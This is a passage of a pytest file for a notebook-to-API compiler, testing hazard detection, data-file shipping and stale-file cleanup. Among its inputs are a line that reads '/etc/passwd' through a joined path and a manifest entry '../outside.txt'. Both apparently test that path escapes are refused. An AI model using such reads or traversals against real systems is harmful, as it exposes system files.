        ("exit_call", "bail", 1, 7, None),
        ("exit_call", "raise SystemExit", 1, 8, None),
    ]


def test_exit_lookalikes_are_not_reported():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import atexit\natexit.register(print)\nsession.exit()\n"
        "raise ValueError('bad')\n"
        "def f(ctx):\n    ctx.quit()\n    raise KeyboardInterrupt\n",
    ]

    assert _find_import_time_hazards(cells) == []


def test_exit_hazard_wording():
    from backend.inspector import startup_warning_lines

    lines = startup_warning_lines({"import_time_hazards": [
        {"kind": "exit_call", "call": "sys.exit", "path": None, "cell": 1, "line": 2},
        {"kind": "exit_call", "call": "raise SystemExit", "path": None, "cell": 2, "line": 3},
    ]})

    assert lines[0] == (
        "Cell 1, line 2: `sys.exit()` ends the process (Jupyter only warned and "
        "carried on) -- the app will exit on startup"
    )
    assert lines[1].startswith("Cell 2, line 3: `raise SystemExit` ends the process")
    assert lines[1].endswith("-- the app will exit on startup")


def test_relative_directory_listings_are_reported_as_glob_patterns():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import os, glob\nfrom pathlib import Path\nfrom glob import glob as g\n"
        "names = os.listdir('data')\n"
        "walked = list(os.walk('corpus/'))\n"
        "csvs = glob.glob('data/*.csv')\n"
        "pngs = g('./imgs/*.png')\n"
        "deep = list(Path('imgs').rglob('*.jpg'))\n"
        "items = list(Path('models').iterdir())\n"
        "pq = list(Path('data').glob('*.parquet'))\n"
        "here = os.listdir('.')\n"
        "everything = glob.glob('*')\n"
        "up = os.listdir('../shared')\n"
        "absolute = os.listdir('/srv/data')\n"
        "dynamic = os.listdir(folder)\n"
        "def later():\n    return os.listdir('data')\n",
    ]

    assert [(h["kind"], h["call"], h["path"]) for h in _find_import_time_hazards(cells)] == [
        ("dir_read", "os.listdir", "data/*"),
        ("dir_read", "os.walk", "corpus/**/*"),
        ("dir_read", "glob.glob", "data/*.csv"),
        ("dir_read", "g", "imgs/*.png"),
        ("dir_read", "rglob", "imgs/**/*.jpg"),
        ("dir_read", "iterdir", "models/*"),
        ("dir_read", "glob", "data/*.parquet"),
    ]


def test_directory_listing_files_are_shipped_and_the_hazard_cleared(tmp_path):
    from backend.compiler import _find_import_time_hazards, find_data_files

    (tmp_path / "data" / "nested").mkdir(parents=True)
    (tmp_path / "data" / "a.csv").write_text("1\n")
    (tmp_path / "data" / "b.txt").write_text("x\n")
    (tmp_path / "data" / "nested" / "c.csv").write_text("3\n")
    (tmp_path / "data" / ".ipynb_checkpoints").mkdir()
    (tmp_path / "data" / ".ipynb_checkpoints" / "a-checkpoint.csv").write_text("old\n")
    (tmp_path / "empty").mkdir()
    notebook = tmp_path / "nb.ipynb"
    cells = [
        "import glob, os\n"
        "csvs = glob.glob('data/*.csv')\n"
        "tree = list(os.walk('data'))\n"
        "nothing = os.listdir('empty')\n"
        "missing = os.listdir('absent')\n"
    ]

    shipped = find_data_files(str(notebook), cells)
    hazards = _find_import_time_hazards(cells, str(notebook))

    assert sorted(shipped) == ["data/a.csv", "data/b.txt", "data/nested/c.csv"]
    assert [(h["kind"], h["path"]) for h in hazards] == [
        ("dir_read", "empty/*"), ("dir_read", "absent/*"),
    ]


def test_compile_ships_listed_directory_so_import_time_listing_works(tmp_path, monkeypatch):
    from backend.compiler import compile_notebook

    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "one.txt").write_text("1")
    (tmp_path / "data" / "two.txt").write_text("2")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import os\n"
        "TOTAL = sum(int(open(os.path.join('data', n)).read()) for n in os.listdir('data'))\n\n"
        "def total(a: int) -> int:\n    return TOTAL + a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert (out / "runtime" / "data" / "two.txt").read_text() == "2"
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["total"](0) == 3


def test_literal_path_expressions_are_resolved_for_data_file_reads():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import os\nimport pandas as pd\nfrom pathlib import Path\n"
        "DATA = os.environ['DATA_DIR']\n"
        "a = pd.read_csv(os.path.join('data', 'sales.csv'))\n"
        "b = open(Path('config') / 'settings.json').read()\n"
        "c = (Path('notes') / 'readme.txt').read_text()\n"
        "d = pd.read_parquet(Path('data', 'big.parquet'))\n"
        "e = open(f'labels.txt').read()\n"
        "f = pd.read_csv(os.path.join('./raw', 'x.csv'))\n"
        "g = pd.read_csv(os.path.join(DATA, 'dynamic.csv'))\n"
        "h = open(f'{DATA}/y.txt').read()\n"
        "i = open(Path('/srv') / 'abs.txt').read()\n"
        "j = open(Path('data') / '/etc/passwd').read()\n"
        "k = os.listdir(Path('imgs') / 'train')\n",
    ]

    assert [(h["kind"], h["path"]) for h in _find_import_time_hazards(cells)] == [
        ("file_read", "data/sales.csv"),
        ("file_read", "config/settings.json"),
        ("file_read", "notes/readme.txt"),
        ("file_read", "data/big.parquet"),
        ("file_read", "labels.txt"),
        ("file_read", "raw/x.csv"),
        ("dir_read", "imgs/train/*"),
    ]


def test_compile_ships_files_read_through_joined_paths(tmp_path, monkeypatch):
    from backend.compiler import compile_notebook

    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "base.txt").write_text("40")
    (tmp_path / "data" / "step.txt").write_text("2")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import os\nfrom pathlib import Path\n"
        "BASE = int(open(os.path.join('data', 'base.txt')).read())\n"
        "STEP = int((Path('data') / 'step.txt').read_text())\n\n"
        "def answer(a: int) -> int:\n    return BASE + STEP + a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert (out / "runtime" / "data" / "base.txt").read_text() == "40"
    assert (out / "runtime" / "data" / "step.txt").read_text() == "2"
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["answer"](0) == 42


def test_module_level_path_constants_resolve_data_file_reads():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import os\nimport pandas as pd\nfrom pathlib import Path\n"
        "DATA_DIR = Path('data')\n"
        "SALES = 'data/sales.csv'\n"
        "MODEL = DATA_DIR / 'model.pkl'\n",
        "df = pd.read_csv(SALES)\n"
        "blob = open(MODEL, 'rb').read()\n"
        "cfg = open(f'{DATA_DIR}/cfg.json').read()\n"
        "imgs = os.listdir(DATA_DIR / 'imgs')\n"
        "notes = (DATA_DIR / 'notes.txt').read_text()\n",
        "TWICE = 'a.csv'\nTWICE = 'b.csv'\nx = pd.read_csv(TWICE)\n"
        "for LOOPED in ['c.csv']:\n    pass\nLOOPED = 'd.csv'\ny = pd.read_csv(LOOPED)\n"
        "ENV = os.environ['P']\nz = pd.read_csv(ENV)\n"
        "ABS = '/srv/x.csv'\nw = pd.read_csv(ABS)\n"
        "FMT = 'data'\nv = open(f'{FMT!r}/x').read()\n"
        "def f():\n    return pd.read_csv(SALES)\n",
    ]

    assert [
        (h["kind"], h["call"], h["path"]) for h in _find_import_time_hazards(cells)
        if h["kind"] != "request_read"
    ] == [
        ("file_read", "pd.read_csv", "data/sales.csv"),
        ("file_read", "open", "data/model.pkl"),
        ("file_read", "open", "data/cfg.json"),
        ("dir_read", "os.listdir", "data/imgs/*"),
        ("file_read", "read_text", "data/notes.txt"),
    ]


def test_compile_ships_files_read_through_path_constants(tmp_path, monkeypatch):
    from backend.compiler import compile_notebook

    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "base.txt").write_text("41")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from pathlib import Path\n"
        "DATA_DIR = Path('data')\n"
        "BASE_FILE = DATA_DIR / 'base.txt'\n"
        "BASE = int(open(BASE_FILE).read())\n\n"
        "def answer(a: int) -> int:\n    return BASE + a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert (out / "runtime" / "data" / "base.txt").read_text() == "41"
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["answer"](1) == 42


def test_unguarded_cuda_placement_is_reported_as_a_startup_hazard():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import torch\n"
        "model = Net().cuda()\n"
        "model.to('cuda')\n"
        "x = torch.zeros(3).to(device='cuda:0')\n"
        "dev = torch.device('cuda')\n"
        "state = torch.load('w.pt', map_location='cuda')\n"
        "torch.cuda.set_device(0)\n",
        "import torch\n"
        "if torch.cuda.is_available():\n    model.cuda()\nelse:\n    model.to('cpu')\n"
        "device = 'cuda' if torch.cuda.is_available() else 'cpu'\n"
        "m = model.cuda() if torch.cuda.device_count() else model\n"
        "try:\n    model.to('cuda')\nexcept RuntimeError:\n    pass\n"
        "model.to('cpu')\nmodel.to(device)\ncpu = torch.device('cpu')\n"
        "def later():\n    return model.cuda()\n"
        "if __name__ == '__main__':\n    model.cuda()\n",
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["line"]) for h in hazards if h["kind"] == "gpu_call"] == [
        ("gpu_call", "cuda", 2),
        ("gpu_call", "model.to", 3),
        ("gpu_call", "to", 4),
        ("gpu_call", "torch.device", 5),
        ("gpu_call", "torch.load", 6),
        ("gpu_call", "set_device", 7),
    ]
    assert ("file_read", "torch.load", "w.pt") in [(h["kind"], h["call"], h["path"]) for h in hazards]


def test_gpu_hazard_wording():
    from backend.inspector import startup_warning_lines

    lines = startup_warning_lines({"import_time_hazards": [
        {"kind": "gpu_call", "call": "model.cuda", "path": None, "cell": 2, "line": 4},
    ]})

    assert lines == [
        "Cell 2, line 4: `model.cuda(...)` needs a CUDA GPU, which the compiled app's "
        "image doesn't have -- guard it with torch.cuda.is_available() -- the app will "
        "fail on startup"
    ]


def test_function_scope_relative_reads_are_reported_with_their_function():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import joblib\nimport pandas as pd\nfrom pathlib import Path\nLABELS = 'labels.txt'\n",
        "def predict(x):\n    model = joblib.load('model.pkl')\n"
        "    def helper():\n        return open(LABELS).read()\n    return model\n"
        "async def notes():\n    return Path('notes.md').read_text()\n"
        "def save(df):\n    open('out.txt', 'w').write('x')\n    pd.read_csv('/abs/x.csv')\n",
    ]

    found = [
        (h["call"], h["path"], h["function"], h["rewritable"])
        for h in _find_import_time_hazards(cells) if h["kind"] == "request_read"
    ]

    assert found == [
        ("joblib.load", "model.pkl", "predict", True),
        ("open", "labels.txt", "predict", True),
        ("read_text", "notes.md", "notes", True),
    ]


def test_shipped_literal_request_reads_are_cleared_and_others_stay_reported(tmp_path):
    from backend.compiler import _find_import_time_hazards, find_data_files

    (tmp_path / "model.txt").write_text("m")
    (tmp_path / "labels.txt").write_text("l")
    notebook = tmp_path / "nb.ipynb"
    cells = [
        "LABELS = 'labels.txt'\n"
        "def a():\n    return open('model.txt').read()\n"
        "def b():\n    return open(LABELS).read()\n"
        "def c():\n    return open('missing.txt').read()\n"
    ]

    assert sorted(find_data_files(str(notebook), cells)) == ["labels.txt", "model.txt"]
    assert [
        (h["function"], h["path"]) for h in _find_import_time_hazards(cells, str(notebook))
    ] == [("c", "missing.txt")]


def test_compile_points_request_time_reads_at_the_shipped_copy(tmp_path, monkeypatch):
    from backend.compiler import compile_notebook

    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "scale.txt").write_text("10")
    (tmp_path / "greeting.txt").write_text("hi")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from pathlib import Path\n\n"
        "def scaled(a: int) -> int:\n    return a * int(open('data/scale.txt').read())\n\n"
        "def greet(name: str) -> str:\n    return Path('greeting.txt').read_text() + ' ' + name\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    source = (out / "runtime" / "notebook_module.py").read_text()
    assert "open(_nb_data_path('data/scale.txt'))" in source
    assert (out / "runtime" / "data" / "scale.txt").read_text() == "10"
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec(source, namespace)

    assert namespace["scaled"](4) == 40
    assert namespace["greet"]("ann") == "hi ann"


def test_request_read_hazard_wording():
    from backend.inspector import startup_warning_lines

    assert startup_warning_lines({"import_time_hazards": [
        {"kind": "request_read", "call": "open", "path": "x.txt", "cell": 1, "line": 3,
         "function": "predict", "rewritable": False},
    ]}) == [
        "Cell 1, line 3: open('x.txt') inside predict() reads a file relative to the "
        "working directory, which the compiled app can't point at a shipped copy -- "
        "every call to predict() will fail"
    ]


def test_path_constants_used_only_as_read_paths_are_redirectable():
    import ast
    from backend.compiler import _redirectable_path_constants

    cells = [
        "import pandas as pd\nfrom pathlib import Path\n"
        "LABELS = 'labels.txt'\nMODEL = 'model.pkl'\nREPORT = 'report.txt'\n"
        "DATA_DIR = Path('data')\nTEXT = 'notes.md'\n"
        "LONG = (\n    'multi'\n    '.txt'\n)\n",
        "def a():\n    return open(LABELS).read()\n"
        "def b():\n    print(MODEL)\n    return pd.read_pickle(MODEL)\n"
        "def c():\n    open(REPORT, 'w').write('x')\n    return open(REPORT).read()\n"
        "def d():\n    return Path(TEXT).read_text() + open(DATA_DIR / 'x').read()\n"
        "def e():\n    return open(LONG).read()\n",
    ]

    assert sorted(_redirectable_path_constants([ast.parse(c) for c in cells])) == ["LABELS", "TEXT"]


def test_compile_redirects_request_time_reads_through_path_constants(tmp_path, monkeypatch):
    from backend.compiler import _find_import_time_hazards, compile_notebook

    (tmp_path / "labels.txt").write_text("cat,dog")
    (tmp_path / "shown.txt").write_text("s")
    notebook = tmp_path / "nb.ipynb"
    body = (
        "LABELS = 'labels.txt'\nSHOWN = 'shown.txt'\nprint(SHOWN)\n\n"
        "def labels(i: int) -> str:\n    return open(LABELS).read().split(',')[i]\n\n"
        "def shown(a: int) -> str:\n    return open(SHOWN).read()\n"
    )
    _write_notebook_importing(notebook, body)
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    source = (out / "runtime" / "notebook_module.py").read_text()
    assert "LABELS = _nb_data_path('labels.txt')" in source
    assert "SHOWN = 'shown.txt'" in source
    assert [
        (h["function"], h["path"]) for h in _find_import_time_hazards([body], str(notebook))
    ] == [("shown", "shown.txt")]
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec(source, namespace)

    assert namespace["labels"](1) == "dog"


def test_recompile_removes_data_files_the_notebook_no_longer_ships(tmp_path):
    from backend.compiler import compile_notebook

    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "a.txt").write_text("1")
    (tmp_path / "data" / "b.txt").write_text("2")
    (tmp_path / "config.json").write_text("{}")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import os\nNAMES = sorted(os.listdir('data'))\nCFG = open('config.json').read()\n\n"
        "def names(a: int) -> int:\n    return len(NAMES) + a\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    runtime = out / "runtime"
    assert (runtime / "data" / "b.txt").exists() and (runtime / "config.json").exists()
    (runtime / "data" / "kept-by-user.log").write_text("not ours")

    (tmp_path / "data" / "b.txt").unlink()
    _write_notebook_importing(
        notebook,
        "import os\nNAMES = sorted(os.listdir('data'))\n\n"
        "def names(a: int) -> int:\n    return len(NAMES) + a\n",
    )
    compile_notebook(str(notebook), str(out))

    assert (runtime / "data" / "a.txt").exists()
    assert not (runtime / "data" / "b.txt").exists()
    assert not (runtime / "config.json").exists()
    assert (runtime / "data" / "kept-by-user.log").exists()
    assert json.loads((runtime / ".shipped_data.json").read_text()) == ["data/a.txt"]


def test_stale_cleanup_drops_emptied_directories_and_ignores_a_bad_manifest(tmp_path):
    from backend.compiler import SHIPPED_DATA_MANIFEST, _sync_shipped_data_files

    source = tmp_path / "src.txt"
    source.write_text("x")
    runtime = tmp_path / "runtime"
    runtime.mkdir()
    _sync_shipped_data_files({"deep/nested/x.txt": source, "./top.txt": source}, runtime)
    assert json.loads((runtime / SHIPPED_DATA_MANIFEST).read_text()) == ["deep/nested/x.txt", "top.txt"]
    (runtime / "notebook_module.py").write_text("")

    manifest = json.loads((runtime / SHIPPED_DATA_MANIFEST).read_text())
    (runtime / SHIPPED_DATA_MANIFEST).write_text(
        json.dumps(manifest + ["../outside.txt", "notebook_module.py", 7])
    )
    (tmp_path / "outside.txt").write_text("keep")
    _sync_shipped_data_files({}, runtime)

    assert not (runtime / "deep").exists()
    assert not (runtime / "top.txt").exists()
    assert not (runtime / SHIPPED_DATA_MANIFEST).exists()
    assert (runtime / "notebook_module.py").exists()
    assert (tmp_path / "outside.txt").read_text() == "keep"

    (runtime / SHIPPED_DATA_MANIFEST).write_text("not json")
    _sync_shipped_data_files({"top.txt": source}, runtime)
    assert (runtime / "top.txt").read_text() == "x"


def test_unshipped_data_hazards_say_why_the_file_stayed_behind(tmp_path, monkeypatch):
    import backend.compiler as compiler_module

    monkeypatch.setattr(compiler_module, "MAX_SHIPPED_DATA_BYTES", 10)
    monkeypatch.delenv(compiler_module.MAX_SHIPPED_DATA_ENV, raising=False)
    (tmp_path / "big.csv").write_text("x" * 50)  # outside the notebook's directory
    notebook = tmp_path / "nb" / "nb.ipynb"
    notebook.parent.mkdir()
    (notebook.parent / "big.csv").write_text("x" * 50)
    (notebook.parent / "used.txt").write_text("u")
    (notebook.parent / "folder.csv").mkdir()
    (notebook.parent / "empty").mkdir()
    cells = [
        "import os\nimport pandas as pd\nUSED = 'used.txt'\nprint(USED)\n"
        "a = pd.read_csv('big.csv')\n"
        "b = pd.read_csv('folder.csv')\n"
        "c = pd.read_csv('gone.csv')\n"
        "d = pd.read_csv('../big.csv')\n"
        "e = os.listdir('empty')\n"
        "def f():\n    return open(USED).read()\n",
    ]

    hazards = compiler_module._find_import_time_hazards(cells, str(notebook))

    assert [(h["path"], h.get("reason")) for h in hazards] == [
        ("big.csv", "size_limit"),
        ("folder.csv", "directory"),
        ("gone.csv", "missing"),
        ("../big.csv", "outside"),
        ("empty/*", "no_matches"),
        ("used.txt", "not_redirectable"),
    ]

    from backend.inspector import startup_warning_lines
    text = startup_warning_lines({"import_time_hazards": hazards})
    assert text[0].endswith(
        "won't ship (shipping it would pass the data size limit (raise it with "
        "NOTEBOOK_TO_API_MAX_DATA_MB)) -- the app will fail on startup"
    )
    assert "(it doesn't exist beside the notebook)" in text[2]
    assert "(nothing beside the notebook matches it)" in text[4]
    assert "(its path isn't a string literal, a read-only path constant, or a one-line" in text[5]


def test_data_size_limit_can_be_raised_from_the_environment(tmp_path, monkeypatch):
    import backend.compiler as compiler_module

    monkeypatch.setattr(compiler_module, "MAX_SHIPPED_DATA_BYTES", 10)
    (tmp_path / "big.csv").write_text("x" * 50)
    cells = ["import pandas as pd\npd.read_csv('big.csv')\n"]
    notebook = tmp_path / "nb.ipynb"

    for value in ("", "abc", "0", "-5"):
        monkeypatch.setenv(compiler_module.MAX_SHIPPED_DATA_ENV, value)
        assert compiler_module.max_shipped_data_bytes() == 10
        assert compiler_module.find_data_files(notebook, cells) == {}

    monkeypatch.setenv(compiler_module.MAX_SHIPPED_DATA_ENV, "0.5")
    assert compiler_module.max_shipped_data_bytes() == 512 * 1024
    assert list(compiler_module.find_data_files(notebook, cells)) == ["big.csv"]
    assert compiler_module._find_import_time_hazards(cells, notebook) == []


def test_inspect_reports_shipped_data_files_with_sizes(tmp_path):
    from backend.inspector import inspect_notebook_data, shipped_data_lines

    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "a.csv").write_text("x" * 2048)
    (tmp_path / "config.json").write_text("{}")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import os, json\nNAMES = os.listdir('data')\nCFG = json.load(open('config.json'))\n\n"
        "def f(a: int) -> int:\n    return a\n",
    )

    data = inspect_notebook_data(notebook_path=str(notebook), output_dir=str(tmp_path / "out"))

    assert data["shipped_data_files"] == [
        {"path": "config.json", "bytes": 2}, {"path": "data/a.csv", "bytes": 2048},
    ]
    assert shipped_data_lines(data) == [
        "Data files shipped with the app (2, 2.0 KB of the 50.0 MB limit):",
        "  config.json  (2 B)",
        "  data/a.csv  (2.0 KB)",
    ]


def test_shipped_data_lines_flag_a_total_near_the_limit(monkeypatch):
    import backend.compiler as compiler_module
    from backend.inspector import shipped_data_lines

    monkeypatch.setattr(compiler_module, "MAX_SHIPPED_DATA_BYTES", 1000)
    monkeypatch.delenv(compiler_module.MAX_SHIPPED_DATA_ENV, raising=False)

    assert shipped_data_lines({}) == []
    assert shipped_data_lines({"shipped_data_files": []}) == []
    under = shipped_data_lines({"shipped_data_files": [{"path": "a", "bytes": 799}]})
    near = shipped_data_lines({"shipped_data_files": [{"path": "a", "bytes": 800}]})
    assert not any("Close to the data size limit" in line for line in under)
    assert near[-1].startswith("  ⓘ Close to the data size limit")


def test_compile_summary_lists_shipped_data_files(tmp_path, capsys):
    from backend.compiler import compile_notebook
    from backend.inspector import print_compile_summary

    (tmp_path / "weights.bin").write_bytes(b"0" * 10)
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "W = open('weights.bin', 'rb').read()\n\ndef size(a: int) -> int:\n    return len(W) + a\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    capsys.readouterr()

    print_compile_summary(str(notebook), str(out))

    output = capsys.readouterr().out
    assert "Data files shipped with the app (1, 10 B of the 50.0 MB limit):" in output
    assert "  weights.bin  (10 B)" in output


def test_hazard_message_covers_every_hazard_kind_without_generic_fallbacks():
    from backend.inspector import hazard_message

    base = {"cell": 1, "line": 2, "path": None}
    cases = {
        "gpu_call": dict(base, kind="gpu_call", call="model.cuda"),
        "dir_read": dict(base, kind="dir_read", call="os.listdir", path="data/*", reason="no_matches"),
        "request_read": dict(base, kind="request_read", call="open", path="x.txt",
                             function="predict", reason="missing"),
        "exit_call": dict(base, kind="exit_call", call="sys.exit"),
        "file_read": dict(base, kind="file_read", call="open", path="big.bin", reason="size_limit"),
    }

    messages = {kind: hazard_message(hazard) for kind, hazard in cases.items()}

    assert messages["gpu_call"][0] == "Import-time hazard"
    assert "needs a CUDA GPU" in messages["gpu_call"][1]
    assert "(nothing beside the notebook matches it)" in messages["dir_read"][1]
    assert messages["request_read"][0] == "Request-time read"
    assert "(it doesn't exist beside the notebook)" in messages["request_read"][1]
    assert messages["request_read"][2] == "every call to predict() will fail"
    assert messages["exit_call"] == (
        "Process exit", "`sys.exit()` ends the process (Jupyter only warned and carried on)",
        "the app will exit on startup",
    )
    assert "NOTEBOOK_TO_API_MAX_DATA_MB" in messages["file_read"][1]


def test_path_taking_openers_and_loaders_are_detected_as_data_file_reads():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import sqlite3, h5py, zipfile, librosa\nimport soundfile as sf\n"
        "import xarray as xr\nimport scipy.io as sio\nimport scipy.io\n"
        "from safetensors.torch import load_file\nfrom scipy.io import loadmat\n"
        "conn = sqlite3.connect('shop.db')\n"
        "mem = sqlite3.connect(':memory:')\n"
        "uri = sqlite3.connect('file:x.db?mode=ro')\n"
        "kw = sqlite3.connect(database='kw.db')\n"
        "h = h5py.File('weights.h5')\n"
        "out = h5py.File('export.h5', 'w')\n"
        "z = zipfile.ZipFile('bundle.zip')\n"
        "zw = zipfile.ZipFile('new.zip', mode='w')\n"
        "m1 = sio.loadmat('a.mat')\nm2 = scipy.io.loadmat('b.mat')\nm3 = loadmat('c.mat')\n"
        "y, sr = librosa.load('clip.wav')\nd, _ = sf.read('tone.flac')\n"
        "ds = xr.open_dataset('climate.nc')\nw = load_file('model.safetensors')\n"
        "c = db.connect('not_a_db.db')\nf = File('not_h5.h5')\n",
    ]

    assert [(h["kind"], h["path"]) for h in _find_import_time_hazards(cells)] == [
        ("file_read", "shop.db"),
        ("file_read", "kw.db"),
        ("file_read", "weights.h5"),
        ("file_read", "bundle.zip"),
        ("file_read", "a.mat"),
        ("file_read", "b.mat"),
        ("file_read", "c.mat"),
        ("file_read", "clip.wav"),
        ("file_read", "tone.flac"),
        ("file_read", "climate.nc"),
        ("file_read", "model.safetensors"),
    ]


def test_compile_ships_sqlite_database_read_at_import_and_request_time(tmp_path, monkeypatch):
    import sqlite3

    from backend.compiler import compile_notebook

    db = sqlite3.connect(tmp_path / "shop.db")
    db.execute("CREATE TABLE prices (item TEXT, cost INTEGER)")
    db.execute("INSERT INTO prices VALUES ('apple', 3)")
    db.commit()
    db.close()
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import sqlite3\n"
        "COUNT = sqlite3.connect('shop.db').execute('SELECT COUNT(*) FROM prices').fetchone()[0]\n\n"
        "def price(item: str) -> int:\n"
        "    conn = sqlite3.connect('shop.db')\n"
        "    return conn.execute('SELECT cost FROM prices WHERE item = ?', (item,)).fetchone()[0] * COUNT\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert (out / "runtime" / "shop.db").is_file()
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["price"]("apple") == 3
    assert not (elsewhere / "shop.db").exists()


def test_missing_sqlite_database_is_reported_as_a_startup_hazard(tmp_path):
    from backend.compiler import _find_import_time_hazards, find_data_files

    notebook = tmp_path / "nb.ipynb"
    notebook.write_text("{}")
    cells = ["import sqlite3\nconn = sqlite3.connect('gone.db')\n"]
    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["path"]) for h in hazards] == [("file_read", "gone.db")]
    assert find_data_files(str(notebook), cells, hazards) == {}


def test_compile_ships_every_file_of_a_directory_a_read_names(tmp_path, monkeypatch):
    from backend.compiler import _find_import_time_hazards, compile_notebook

    model = tmp_path / "saved_model"
    (model / "variables").mkdir(parents=True)
    (model / "config.txt").write_text("7")
    (model / "variables" / "weights.txt").write_text("6")
    (model / ".ipynb_checkpoints").mkdir()
    (model / ".ipynb_checkpoints" / "config-checkpoint.txt").write_text("stale")
    source = (
        "import os\n\n"
        "def load_model(folder):\n"
        "    def part(name):\n"
        "        with open(os.path.join(folder, name)) as fh:\n"
        "            return int(fh.read())\n"
        "    return part('config.txt') * part(os.path.join('variables', 'weights.txt'))\n\n"
        "MODEL = load_model('saved_model')\n\n"
        "def predict(x: int) -> int:\n"
        "    return load_model('./saved_model') + x\n"
    )
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"

    assert _find_import_time_hazards([source], str(notebook)) == []
    compile_notebook(str(notebook), str(out))

    runtime = out / "runtime"
    assert (runtime / "saved_model" / "config.txt").read_text() == "7"
    assert (runtime / "saved_model" / "variables" / "weights.txt").read_text() == "6"
    assert not (runtime / "saved_model" / ".ipynb_checkpoints").exists()
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(runtime / "notebook_module.py")}
    exec((runtime / "notebook_module.py").read_text(), namespace)

    assert namespace["MODEL"] == 42
    assert namespace["predict"](1) == 43


def test_directory_reads_past_the_size_cap_or_empty_say_why(tmp_path, monkeypatch):
    import backend.compiler as compiler_module

    monkeypatch.setattr(compiler_module, "MAX_SHIPPED_DATA_BYTES", 10)
    monkeypatch.delenv(compiler_module.MAX_SHIPPED_DATA_ENV, raising=False)
    notebook = tmp_path / "nb.ipynb"
    (tmp_path / "big_model").mkdir()
    (tmp_path / "big_model" / "a.bin").write_text("x" * 8)
    (tmp_path / "big_model" / "b.bin").write_text("x" * 8)
    (tmp_path / "empty_model").mkdir()
    cells = [
        "import pandas as pd\n"
        "a = pd.read_parquet('big_model')\n"
        "b = pd.read_parquet('empty_model')\n",
    ]

    hazards = compiler_module._find_import_time_hazards(cells, str(notebook))
    shipped = compiler_module.find_data_files(str(notebook), cells, hazards)

    assert [(h["path"], h.get("reason")) for h in hazards] == [
        ("big_model", "size_limit"),
        ("empty_model", "directory"),
    ]
    assert list(shipped) == ["big_model/a.bin"]


def test_shipped_as_directory_matches_only_whole_path_segments():
    from backend.compiler import _shipped_as_directory

    shipped = {"model/a.bin": None, "models_old/b.bin": None}

    assert _shipped_as_directory("model", shipped)
    assert _shipped_as_directory("./model/", shipped)
    assert not _shipped_as_directory("mod", shipped)
    assert not _shipped_as_directory(".", shipped)


def test_imports_needing_system_libraries_add_their_apt_packages():
    cells = [
        "# notebook-to-api: apt-requires curl\n# !apt-get install -y ffmpeg\n"
        "import cv2\nimport lightgbm as lgb\nfrom pydub import AudioSegment\n"
        "import librosa.display\nimport numpy as np\n",
        "def f(x):\n    import pytesseract\n    return x\n",
        "this is not python (\n",
    ]

    assert _extract_explicit_apt_packages(cells) == [
        "curl", "ffmpeg", "libgl1", "libglib2.0-0", "libgomp1",
        "libsndfile1", "tesseract-ocr",
    ]


def test_imports_of_binding_packages_add_the_system_package_they_load():
    cells = [
        "import graphviz\nfrom cairosvg import svg2png\nimport sounddevice as sd\n",
        "from weasyprint import HTML\nimport tabula\nimport camelot.io\nimport ffmpeg\n",
        "import graphviz_helpers\nimport numpy\n",
    ]

    assert _extract_explicit_apt_packages(cells) == [
